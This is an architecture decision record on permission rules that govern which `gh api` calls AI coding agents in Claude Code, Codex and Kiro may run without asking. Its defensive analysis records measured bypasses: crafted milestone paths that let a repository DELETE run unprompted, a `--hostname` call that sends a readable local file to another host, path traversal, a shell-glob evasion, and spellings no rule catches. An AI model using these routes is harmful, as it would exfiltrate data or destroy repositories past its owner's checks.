# ADR-0048: The baseline renders the `gh api` rules; the floor's write-method denies and `mhw milestone` leave

- **Status:** ~~proposed~~ accepted (ratified by the owner on 2026-12-19, [«sim, ratifico a ADR-0048»](https://github.com/tedeuxx/mhw/issues/692#issuecomment-7870142931); the floor change is the owner's decision of 2026-11-23; the rule set below is
  the agents' rendering of it, for his ratification)
- **Date:** 2026-11-24
- **Deciders:** the owner (written by agents-lead)
- **Amends:** [ADR-0016](0016-user-level-deny-floor-rendered-per-harness.md) (the eight `gh api` write
  entries leave the floor) and [ADR-0031](0031-pre-authorisation-allow-list-behind-the-admin-floor.md)
  (the `route` kind's one member, `mhw milestone read`, leaves the allow list)
- **Issue:** [#593](https://github.com/tedeuxx/mhw/issues/593) (slice 7a of the
  [CLI native baseline PRD](../mhw-product-requirements-document-cli-native-baseline.md), section 5)

## Context and problem

`mhw milestone read|create|update|close` existed because `gh` has no milestone subcommand and a raw
`gh api` write was denied twice: by the floor's eight method-first prefixes (`gh api -X POST`, …,
`gh api --method DELETE`) and by the owner's own hand-kept `Bash(gh api:*)` deny in
`~/.claude/settings.json` (mhw#242). The command reached the write API only because no permission rule
reads inside a program, which its own header called a hole. The PRD (section 5) removes the command:
the method skills call `gh api` themselves, and a native rule allows the milestones endpoint.

A deny beats an allow in every harness this repository renders to, so an allow for the milestones
endpoint cannot work beside a deny that matches the same command. In planning poker both estimators
raised it, and the owner decided, on 2026-11-23:

- *«Abrir o deny»* ([comment](https://github.com/tedeuxx/mhw/issues/593#issuecomment-7108759116)):
  remove the `gh api` write-method denies from the floor and allow the milestones endpoint;
- *«Mover para o baseline»* ([comment](https://github.com/tedeuxx/mhw/issues/593#issuecomment-7109429072)):
  mhw manages the `gh api` rules itself, the same in the three harnesses, and
  install retires his hand-kept `Bash(gh api:*)` entry with a backup.

**This weakens the policy floor, by the owner's decision.** The eight entries leave
`global/deny-floor.conf`, the source of every layer the floor renders to: the user settings, the Codex
floor rules, the Kiro floor and the admin layer, where no session flag could drop them. What replaces
them is user-level only. (What stays on a machine already installed is in the decision outcome.)

## Decision drivers

- The milestone acts of the rites (create, read, update, close) run without a reviewed hole.
- The owner's rule set, in his words on the Issue: `gh api` reads pass; writes are denied except the
  milestones endpoint.
- Report what a prefix rule can hold, per harness, and name what it cannot.

## Considered options

1. **The baseline renders a `gh api` rule set at user level, and the skills spell the endpoint first
   (chosen).** The milestone writes are written `gh api repos/<owner>/<repo>/milestones[/<number>] -X …`.
   The rule set denies the method-first write spellings and allows the milestone family. Because the two
   spellings differ in their first word after `gh api`, the deny never matches a milestone command the
   skills write, so the allow works beside it. *Trade-off:* a write spelled endpoint-first to another
   endpoint matches neither and is asked, not denied; and the method-first denies are user-level now,
   not in the admin layer.
2. **Keep the floor's eight entries and only add the allow.** A milestone write spelled endpoint-first
   is not caught by them either, so this would have worked too and kept the admin layer. *Rejected:* the
   owner decided to open the deny, and the brief of this slice carries that decision; this record names
   the alternative so a later reader sees it was available. **What his decision changes in effect, said
   plainly for his ratification:** option 1 renders the same method-first spellings again, at user level,
   because his rule set says writes are denied except the milestones endpoint. So a method-first write
   stays denied (not asked, as his first comment on the Issue foresaw); what leaves is the admin-layer
   copy, and his broad deny.
3. **Render no method-first deny at all, so every write except the milestones is asked.** The literal
   reading of the first comment (*"other gh api writes go from denied to asked"*). *Rejected* for the
   later rule set in the Issue body (*"writes are denied except the milestones endpoint"*), which option
   1 holds for the spellings a prefix can reach. Taking the four `deny-method` lines out of
   `global/gh-api.conf` turns option 1 into this one.
4. **Keep `mhw milestone`.** *Rejected* by the PRD: the command was a program the permission layer
   cannot see into.

## Decision outcome

**The floor.** The eight `gh api -X|--method POST|PUT|PATCH|DELETE` entries leave
`global/deny-floor.conf`. ~~The Claude Code settings merge and the Kiro floor never remove a rule an
earlier install appended, so on an upgraded machine the eight stay there until uninstall~~ *(struck in
this slice: the PROD canary's upgrade run showed the eight then stayed unrecorded in `settings.json` and
survived uninstall, and kept the Kiro file from equalling the floor)*. Since #593 an install removes a
floor rule it had recorded as its own once that rule leaves the floor: from `permissions.deny` in the
Claude Code settings, and as a pattern of the Kiro rule mhw appended. A rule the owner wrote is never
touched, and a settings file stamped before the ownership record existed removes nothing. The Codex
floor rules file is rendered whole and loses them. What `mhw install-admin` does with a rule that left
the source was not checked in this slice; the canary's admin checks, which compare the throwaway admin
root with the floor, passed on the upgrade run.

**The rule set's source is `global/gh-api.conf`**, beside the floor and the allow list, a closed grammar
(`deny-method`, `allow-endpoint`, `retire-deny`, each with a closed set of values in
`src/render/gh-api.js`; anything else refuses the step before it writes). `mhw install-user` hands it to
the allow-list step whenever the file is there, and the step renders it in every tier (narrow and wide),
because the owner's rule set is not tier-dependent and Kiro is rendered narrow only. The source file gets
the same `Edit` deny as the allow list, since taking a `deny-method` line out of it weakens the set. A tree
without the file renders none of it, which is how the installer goldens recorded from frozen sources stay
valid.

**The repositories are overlay values** (PR #618, finding P1; the owner's route 2, recorded on
[the PR](https://github.com/tedeuxx/mhw/pull/618#issuecomment-7435320659), 2026-12-05). The milestones
allow names each repository listed in `overlay/gh-api.conf` (`allow-repo <owner>/<repo>`; today
`tedeuxx/mhw` and `tedeuxx/tadeumendonca-io`, the repositories whose milestones the rites write).
`global/gh-api.conf` may not name a repository, and the overlay file may hold nothing but those lines;
anything else refuses the step. **With no repository listed, no allow is rendered** (no overlay, no file,
or a file with no entry): a milestone call is then asked like any other write, and the method-first
denies and the retirement are rendered as before.

| | Claude Code | Codex | Kiro |
| --- | --- | --- | --- |
| milestone family (read and write, endpoint first), in each repository `overlay/gh-api.conf` names | allow ~~`Bash(gh api repos/*/milestones*)`~~ `Bash(gh api repos/<owner>/<repo>/milestones*)`, one per repository | **no rule** | allow: an anchored CLI 2.x pattern and a V3 match list, per repository |
| write, method first (`-X POST`, `-XPOST`, `--method POST`, `--method=POST`, and PUT, PATCH, DELETE: 16 spellings) | deny | forbidden | **no rule**: asked |
| write, endpoint first, to another endpoint | asked | no rule | asked |
| any other read | asked | no rule | asked |

*Amended 2026-12-17 ([ADR-0070](0070-agents-may-make-the-tracker-acts-through-gh-api.md), #682):* the
`issues` and `pulls` endpoints are allowed beside the milestones, in the same per-repository form on
Claude Code and in a narrower form on Kiro, and a new `deny-subpath` kind denies the merge, review and
DELETE sub-paths of those endpoints for every repository on Claude Code. The "write, endpoint first, to
another endpoint" row now means an endpoint other than those three. ADR-0070 carries their rules and
residuals. It also widens the host bound below from `Bash(gh api *--hostname*)` to
`Bash(gh api *hostname*)`, because a shell glob (`[-]-hostname`) reached another host past the narrower
one (PR #684 lens, K1c, measured on Claude Code 2.1.352).

"Asked" is the harness's own decision for a command no rule allows. On Codex, "no rule" leaves the
command to the sandbox and the approval policy of the profile in use.

**What "reads pass" means here.** No rule of the set denies a read. Only the milestone reads are
pre-authorised; any other read is asked, because `gh api <endpoint> -f key=value` switches to `POST`
without a method flag: a prefix allow on `gh api <endpoint>` would admit that write too.

**The retirement.** Install removes exactly `Bash(gh api:*)` from `permissions.deny` in
`~/.claude/settings.json`, keeping the previous file as `settings.json.pmhwc-gh-api-backup` (owner-only).
It never overwrites that backup: when it already exists and the entry is there again, install refuses,
leaves the entry and says so; the milestone allow then has no effect. `check` reports the entry as drift;
a dry run says what it would change. Uninstall adds the entry back to `permissions.deny` when the backup
holds it, then removes the backup. Any other spelling of a `gh api` deny the owner wrote stays.

**`mhw milestone` leaves the CLI**: it is an unknown subcommand like any other. `global/allow-list.conf`
carries no `route` entry. The installer still accepts the kind's one member, `mhw milestone read`, only so
the inputs recorded from the deleted shell step still parse; such an entry would match an unknown
subcommand. The installed package directory keeps its `Edit` deny.

**The skills** (`sprint-planning`, `sprint-retrospective`, `agents-configuration`, `new-issue`) carry
the procedure: list before create and refuse a duplicate title; the description only through
`-F description=@<file>`; read the milestone again just before an update and stop when its description
differs from the one the update was composed against (the expect-before-update guard of the old command,
now an instruction: no mechanism compares the two, and like the old one it is a preflight, not
compare-and-swap); read before a close and close only an open milestone.

## What the rules hold, and what they do not

Measured where a harness offers an instrument; modelled otherwise, and said which.

- **Codex: measured** with `codex execpolicy check` (codex-cli 0.163.0, on the rules file the step
  rendered into a throwaway home, 2026-11-24): every row of the test's table gave the expected
  decision, the method-first writes `forbidden`, a milestone call spelled endpoint first and a read no
  rule. `test/render/gh-api.test.js` runs that check whenever `codex` is on `PATH`, beside the model;
  where it is not (whether a CI runner carries it was not checked), only the model runs.
- **Claude Code and Kiro: modelled, not measured** in a running session. The test evaluates the rendered
  files with a model of each matcher (deny before ask before allow; `:*` a token boundary; `*` any text;
  Kiro's CLI 2.x patterns as regular expressions).
- ~~**The Claude Code allow is wider than the milestones endpoint.** Its `*` crosses spaces and slashes, so
  `gh api repos/o/r/issues -f body=x/milestones -X POST` matches it and runs without a prompt. The Kiro
  V3 match list has the same width; the Kiro CLI 2.x pattern pins one owner/repository pair and an
  optional number. The test names both.~~ *(Struck 2026-12-05, PR #618 finding P1: the example
  understated the reach. The unpinned `Bash(gh api repos/*/milestones*)` admitted any `gh api` write under
  `repos/` whose text carried `/milestones` anywhere: a repository DELETE
  (`gh api repos/<o>/<r> -X DELETE -f note=/milestones`, measured by the gate to run with no prompt on
  Claude Code 2.1.331), a ref force-update and an Actions secret write, acts the floor denies by name
  through other commands. The Kiro V3 match list had the same width; the Kiro CLI 2.x pattern matched the
  shape `<name>/<name>`, any pair.)*
- ~~**The allow is pinned to the overlay's repositories.** Each rule starts with the literal path
  `gh api repos/<owner>/<repo>/milestones` (Claude Code, Kiro V3) or anchors it (Kiro CLI 2.x, the names
  escaped), so a write to another endpoint matches only when its own path begins with that milestones
  path; a `/milestones` in a field value, a repository DELETE, a ref update and a secret write are asked.~~
  *(Struck 2026-12-05, PR #618, agents-lead lens at `f109419`: the pin bounds the path's start and
  nothing after it. Measured on Claude Code 2.1.337 against the pinned allow alone:
  `gh api repos/tedeuxx/mhw/milestones --hostname <any-host> -F description=@<file>` ran with no prompt,
  so any readable file could go to a third-party host; a `milestones/../..` traversal was allowed by the
  permission layer too.)*
- **The allow is pinned to the overlay's repositories, and bounded.** Each rule starts with the literal
  path `gh api repos/<owner>/<repo>/milestones` (Claude Code, Kiro V3) or anchors it (Kiro CLI 2.x, the
  names escaped): a `/milestones` in a field value, a repository DELETE, a ref update and a secret write
  are asked. Beside the allow, and only where one is rendered, two Claude Code denies bound what follows
  the path: `Bash(gh api *--hostname*)` (another host, which would receive the request and any
  `-F @<file>` body) and `Bash(gh api *..*)` (a path traversal, in the endpoint or a field). They apply to
  every `gh api` call, and a deny beats an allow. The lens measured both holding on Claude Code 2.1.337
  while the skills' spelling (`gh api repos/tedeuxx/mhw/milestones -X GET -f state=all -f per_page=1 --jq length`)
  still ran; here they are modelled. The Kiro CLI 2.x tail admits no `..` and no token starting `--h`
  (so neither `--help` nor `--header`, which the skills do not use); the Kiro V3 rule carries the same two
  globs in its `exclude` list (modelled, as the rest of the V3 form). The test's table holds each row.
  **Residuals:** a traversal reaching another endpoint was **measured once, read-only: a GET of
  `repos/tedeuxx/mhw/milestones/../..` on api.github.com returned 404**; it is now denied anyway. A
  case variant of the owner or repository name matches no rule and is asked. A host set outside the
  command (the `GH_HOST` environment variable or `gh`'s own configuration) is not seen by any rule.
  Within the two repositories, `-F description=@<file>` still publishes any readable local file into a
  milestone without a prompt. Codex has no allow, so none of this applies there.
- **A milestone write spelled method first is denied** in Claude Code (the deny beats the allow) and
  forbidden in Codex. The skills spell the endpoint first; the test names the denied spelling.
- **Asked is not a person.** Under Claude Code's auto mode a command no rule decides goes to the
  auto-mode classifier, not to a prompt the owner answers; the `scm` skill records a hook `ask` that ran
  with no prompt there, and a settings `ask` in auto mode on the current build is not measured
  ([ADR-0040](0040-presence-conditioned-secret-renewal-through-the-browser.md)). An endpoint-first write
  to any endpoint, and any write on Kiro, reaches that decision, where before the owner's broad rule
  denied it.
- **Not caught by any rule:** a lower-case method (`-X post`), a method after another option
  (`gh api -H x -X POST …`), `-f`/`-F`/`--input` with no method flag (gh then sends POST), GraphQL
  mutations (`gh api graphql -f query='mutation …'`), and `gh api` run inside a script or another
  program.
- **Windows** renders no allow list (ADR-0031), so there the rule set and the retirement are not
  rendered; the floor's eight entries are gone there too.

## Consequences

- Good: the rites' milestone acts run through `gh api` with no program in between; the owner's rule set
  is rendered and versioned instead of hand-kept; the hole `mhw milestone` relied on is gone.
- Bad: the floor is weaker: the eight write entries leave the admin layer; an endpoint-first write to
  any endpoint goes from denied (by the owner's broad rule) to asked; a write through `-f` with no method
  flag was never caught and still is not; Codex has no pre-authorised milestone act; ~~the Claude Code
  and Kiro V3 allow admit a crafted write whose text carries `/milestones`;~~ the allow is pinned to the
  overlay's repositories and bounded against another host and a traversal, so a machine without that file
  pre-authorises no milestone call, and the two bounding denies also refuse every other `gh api` call
  that carries `--hostname` or `..`; the narrow tier, read-only
  until now, pre-authorises one write family, the milestones.

## Links

- [#593](https://github.com/tedeuxx/mhw/issues/593), [#242](https://github.com/tedeuxx/mhw/issues/242),
  [#475](https://github.com/tedeuxx/mhw/issues/475), [#537](https://github.com/tedeuxx/mhw/issues/537)
- [ADR-0016](0016-user-level-deny-floor-rendered-per-harness.md),
  [ADR-0031](0031-pre-authorisation-allow-list-behind-the-admin-floor.md)

## Amendment 2026-12-24: the denies move to the deny list ([#759](https://github.com/tedeuxx/mhw/issues/759))

Status: accepted with the merge of the pull request that adds it, under the owner's [standing authorization](https://github.com/tedeuxx/mhw/issues/757#issuecomment-8038442547) of 2026-12-24, as it carries out decision 62 of revision 6.

This rule set now renders only the allows of the repositories the overlay names. ~~The method-first POST, PUT and PATCH
denies~~ leave: no allow matches a call that names the method before the endpoint, so auto mode judges it. Outside auto mode, Manual asks; in a cloud
session's Accept edits mode Claude Code runs most commands without asking (documented), so there only the deny list and the rulesets hold. The DELETE,
review, `hostname` and `..` (now `/..`) denies stay, as six patterns in `global/permissions.json`: the allows would let those calls through unjudged. A write to a secret, a ruleset or a branch protection is refused there too, by 18 more, and a field that makes a repository public, by 4.
Written and tested against a model of the matcher; not installed.
